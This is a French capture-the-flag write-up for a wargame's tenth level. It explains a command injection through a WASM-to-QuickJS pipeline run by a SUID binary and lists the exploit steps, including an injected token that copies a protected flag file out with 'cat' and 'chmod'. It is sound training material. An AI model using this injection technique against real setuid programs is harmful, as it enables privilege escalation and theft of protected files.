# Level10 (boss) — enzo : injection de commande via la chaîne WASM → QuickJS

## Vulnérabilité
enzo_runner (SUID flag10) fait setresuid(flag10) puis exécute, en flag10 :
    wasmtime enzo.wasm | qjs validate.js
La sortie du wasm (enzo.wasm, modifiable par le groupe level10) est l'entrée de
validate.js (lisible). validate.js parse un token "v1:<champ>:<signature>" et, si
valide, appelle std.popen('logger -t appd ' + champ, 'r') — le champ est concaténé
dans une commande shell SANS filtrage. Le validateur de charset (_schema.validators)
qui semble bloquer les métacaractères n'est JAMAIS appelé dans le pipeline (code mort).
=> injection de commande via un ';' dans le champ, exécutée en flag10.

## Contraintes du token (à satisfaire)
- format: v1:<champ>:<sig>, le champ sans ':' ni caractères de contrôle ;
- sig = FNV-1a 32 bits du champ, en 8 hex (vérif _verify) ;
- routage: sig doit commencer par fc / d0 / a4 (sinon "no handler").
On ajuste la signature avec un padding après un '#' (commentaire shell) jusqu'au
bon préfixe de hash.

## Exploit
1. Script (mk.py) : brute-force le padding -> token "v1:x;cat /home/flag10/.flag >
   /tmp/f10; chmod 644 /tmp/f10 #<pad>:<sig>", et génère un enzo.wat qui écrit ce
   token sur stdout (WASI fd_write).
2. wat2wasm /tmp/enzo.wat -o /tmp/enzo.wasm ; cp -> /opt/snowcrash/level10/enzo.wasm
3. /opt/snowcrash/level10/enzo_runner   # le champ s'exécute en flag10
4. cat /tmp/f10